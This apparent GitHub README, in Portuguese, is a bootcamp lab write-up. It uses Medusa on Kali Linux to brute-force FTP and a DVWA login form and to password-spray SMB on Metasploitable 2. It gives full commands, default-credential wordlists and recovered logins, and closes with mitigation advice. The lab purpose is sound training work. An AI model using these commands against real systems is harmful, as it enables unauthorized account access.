# dio-brute-force-medusa-kali
Simulação de ataque de Brute Force e Password Spraying com Medusa e Kali Linux (desafio do Bootcamp cibersegurança do zero a pratica da Dio)
```markdown
# 🛡️ Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux

Projeto prático desenvolvido para o desafio da **DIO (Digital Innovation One)** com o objetivo de simular cenários de ataques de força bruta e *password spraying* em um ambiente controlado, utilizando **Kali Linux**, **Medusa**, **Metasploitable 2** e **DVWA**, além de propor medidas técnicas de mitigação e defesa.

> ⚠️ **Aviso Legal e Ético:** Todo o conteúdo, comandos e testes descritos neste repositório foram executados exclusivamente em um **laboratório virtual isolado** (rede *Host-Only*), com fins estritamente educacionais e de auditoria de segurança defensiva. A execução dessas técnicas em sistemas sem autorização prévia e explícita é ilegal.

---

## 📋 Índice

1. [Objetivos do Projeto](#-objetivos-do-projeto)
2. [Arquitetura e Configuração do Ambiente](#-arquitetura-e-configuração-do-ambiente)
3. [Reconhecimento Inicial com Nmap](#-reconhecimento-inicial-com-nmap)
4. [Preparação das Wordlists](#-preparação-das-wordlists)
5. [Cenário 1: Força Bruta em Serviço FTP](#-cenário-1-força-bruta-em-serviço-ftp)
6. [Cenário 2: Automação de Tentativas em Formulário Web (DVWA)](#-cenário-2-automação-de-tentativas-em-formulário-web-dvwa)
7. [Cenário 3: Password Spraying em SMB com Enumeração de Usuários](#-cenário-3-password-spraying-em-smb-com-enumeração-de-usuários)
8. [Medidas de Mitigação e Prevenção](#-medidas-de-mitigação-e-prevenção)
9. [Conclusão e Aprendizados](#-conclusão-e-aprendizados)
10. [Referências](#-referências)

---

## 🎯 Objetivos do Projeto

- Compreender o funcionamento de ataques de força bruta e *password spraying* em diferentes protocolos (FTP, HTTP e SMB).
- Configurar um laboratório seguro e isolado utilizando VirtualBox em rede interna (*Host-Only*).
- Utilizar o **Kali Linux** e a ferramenta **Medusa** para auditar credenciais fracas de forma automatizada.
- Validar acessos obtidos e documentar evidências técnicas de forma estruturada.
- Identificar vulnerabilidades de autenticação e propor contramedidas eficazes.

---

## 🖥️ Arquitetura e Configuração do Ambiente

O laboratório foi montado no **VirtualBox** utilizando duas máquinas virtuais conectadas exclusivamente via **Placa de Rede Exclusiva de Anfitrião (Host-Only Adapter)**, garantindo isolamento total da internet e da rede local física.

| Máquina Virtual | Sistema Operacional | Papel | IP Exemplo (Rede Host-Only) |
| :--- | :--- | :--- | :--- |
| **Atacante** | Kali Linux | Auditoria e execução dos testes | `192.168.56.101` |
| **Alvo** | Metasploitable 2 | Servidor vulnerável (FTP, DVWA, SMB) | `192.168.56.102` |

### Passos de Configuração no VirtualBox:
1. Acesse **Arquivo > Ferramentas > Gerenciador de Rede** e garanta que existe uma rede `vboxnet0` com servidor DHCP ativo (faixa `192.168.56.0/24`).
2. Nas configurações de **Rede** de ambas as VMs, defina o Adaptador 1 como **Conectado a: Placa de Rede Exclusiva de Anfitrião** (`vboxnet0`).
3. Inicie ambas as VMs e confirme os endereços IP com `ip a` (no Kali) e `ifconfig` (no Metasploitable 2).
4. Teste a conectividade a partir do Kali Linux:
   ```bash
   ping -c 4 192.168.56.102

```

---

## 🔍 Reconhecimento Inicial com Nmap

Antes de iniciar os testes simulados, foi realizado um mapeamento de portas e versões de serviços no alvo para confirmar a exposição dos protocolos FTP (21), HTTP (80) e SMB (139/445):

```bash
nmap -sV -p 21,80,139,445 192.168.56.102

```

**Saída esperada (resumo):**

* `21/tcp open ftp` — vsftpd 2.3.4
* `80/tcp open http` — Apache httpd 2.2.8 (contendo o DVWA)
* `139/tcp open netbios-ssn` — Samba smbd 3.X - 4.X
* `445/tcp open netbios-ssn` — Samba smbd 3.X - 4.X

---

## 📝 Preparação das Wordlists

Para simular credenciais comuns em um teste ágil e controlado, foram criadas duas listas simples disponíveis na pasta `/wordlists`:

* **`wordlists/users.txt`:**
```text
root
admin
user
msfadmin
service
postgres

```


* **`wordlists/passwords.txt`:**
```text
123456
password
admin
toor
msfadmin
service
postgres

```



---

## 🚀 Cenário 1: Força Bruta em Serviço FTP

O protocolo FTP (porta 21) transmite credenciais em texto claro e não possui proteção nativa contra múltiplas tentativas de login.

### Comando Medusa utilizado:

```bash
medusa -h 192.168.56.102 -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -t 4

```

**Explicação das flags:**

* `-h`: Endereço IP do host alvo.
* `-U`: Caminho da lista de usuários.
* `-P`: Caminho da lista de senhas.
* `-M`: Módulo do serviço (`ftp`).
* `-t`: Número de threads simultâneas (`4`).

### Validação do Acesso:

Com as credenciais válidas descobertas (ex.: `msfadmin:msfadmin` ou `user:user`), o acesso foi validado conectando-se diretamente ao serviço:

```bash
ftp 192.168.56.102

```

Após informar usuário e senha, o servidor retorna `230 Login successful.`

---

## 🌐 Cenário 2: Automação de Tentativas em Formulário Web (DVWA)

O **DVWA (Damn Vulnerable Web Application)** está acessível no navegador do Kali em `http://192.168.56.102/dvwa/`.

* Credenciais padrão para acessar o painel DVWA: `admin` / `password`.
* No menu **DVWA Security**, defina o nível como **Low**.
* Em seguida, acesse o módulo **Brute Force** (`/dvwa/vulnerabilities/brute/`).

### Captura do Cookie de Sessão:

Para que o Medusa consiga interagir com a área autenticada do DVWA, é necessário informar o `PHPSESSID` da sua sessão ativa (obtido via DevTools do navegador em *Armazenamento/Cookies* ou via *Burp Suite*).

### Comando Medusa utilizado:

```bash
medusa -h 192.168.56.102 -U wordlists/users.txt -P wordlists/passwords.txt -M web-form -m FORM:"dvwa/vulnerabilities/brute/" -m DENY-SIGNAL:"Username and/or password incorrect." -m FORM-DATA:"get?username=^USER^&password=^PASS^&Login=Login" -m COOKIE:"PHPSESSID=SEU_COOKIE_AQUI; security=low" -t 4

```

**Explicação das flags do módulo `web-form`:**

* `FORM`: Caminho relativo do formulário de login no alvo.
* `DENY-SIGNAL`: Mensagem de erro exata retornada quando a credencial falha.
* `FORM-DATA`: Estrutura da requisição (`get` com os campos mapeados para `^USER^` e `^PASS^`).
* `COOKIE`: Cookie de sessão e nível de segurança do DVWA.

### Validação do Acesso:

Ao encontrar a combinação válida (ex.: `admin:password`), o acesso foi confirmado testando as credenciais diretamente no formulário web do DVWA, exibindo a mensagem *"Welcome to the password protected area admin"*.

---

## 🗂️ Cenário 3: Password Spraying em SMB com Enumeração de Usuários

No **Password Spraying**, em vez de testar milhares de senhas contra um único usuário (o que gera bloqueios rápidos), testamos **uma única senha comum contra vários usuários**.

### Passo 1: Enumeração de Usuários via SMB

Antes do ataque, enumeramos os usuários válidos do sistema usando `enum4linux`:

```bash
enum4linux -U 192.168.56.102

```

Os usuários identificados foram adicionados ao arquivo `wordlists/users.txt`.

### Passo 2: Password Spraying com Medusa

Testando a senha única (`password` ou `msfadmin`) contra toda a lista de usuários enumerados no serviço SMB (porta 445):

```bash
medusa -h 192.168.56.102 -U wordlists/users.txt -p msfadmin -M smbnt -t 2

```

*(A flag `-p` minúscula define uma senha única, caracterizando o Password Spraying).*

### Validação do Acesso:

Com as credenciais válidas obtidas, validamos o compartilhamento acessível via `smbclient`:

```bash
smbclient -L //192.168.56.102 -U msfadmin

```

---

## 🛡️ Medidas de Mitigação e Prevenção

A partir dos testes realizados, foram identificadas as seguintes medidas recomendadas para proteger cada serviço:

| Serviço / Camada | Vulnerabilidade Explorada | Recomendação de Mitigação |
| --- | --- | --- |
| **Geral (Autenticação)** | Senhas fracas e previsíveis | Implementar política de senhas fortes (mínimo de 12+ caracteres) e **MFA (Autenticação Multifator)**. |
| **FTP (Porta 21)** | Tráfego em texto claro e tentativas ilimitadas | Substituir FTP por **SFTP/FTPS**, desativar login anônimo e restringir acesso por firewall/IP. |
| **Web (DVWA / HTTP)** | Ausência de limite de requisições no login | Aplicar **Rate Limiting**, bloqueio temporário de conta (*Account Lockout*), **CAPTCHA** e uso de **WAF**. |
| **SMB (Portas 139/445)** | Enumeração de usuários e senhas padrão | Desabilitar SMBv1, restringir portas 139/445 à rede interna (nunca expor à internet) e desativar enumeração anônima. |
| **Monitoramento** | Falta de detecção de força bruta | Implantar **Fail2ban**, alertas em **SIEM** e logs centralizados para identificar múltiplas falhas de login por IP. |

---

## 📚 Conclusão e Aprendizados

Este desafio permitiu consolidar na prática como ataques de força bruta e *password spraying* exploram falhas simples de configuração e senhas fracas em protocolos amplamente utilizados (FTP, HTTP e SMB). Mais do que executar a ferramenta Medusa, o exercício reforçou a importância de:

1. Mapear corretamente o ambiente antes de qualquer teste.
2. Utilizar o isolamento de rede em laboratórios de cibersegurança.
3. Documentar evidências de forma reproduzível.
4. Traduzir cada descoberta ofensiva em ações concretas de defesa e hardening.

---

## 🔗 Referências

* [Kali Linux – Site Oficial](https://www.kali.org/)
* [Medusa – Documentação Oficial](https://github.com/jmk-foofus/medusa)
* [DVWA – Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
* [Nmap – Manual Oficial](https://nmap.org/docs.html)
* [GitHub Markdown – Guia de Sintaxe](https://docs.github.com/pt/get-started/writing-on-github/getting-started-with-writing-and-formatting-on-github/basic-writing-and-formatting-syntax)

#OBS: foi utilizado iA para a elaboração do (README.md).
```

```
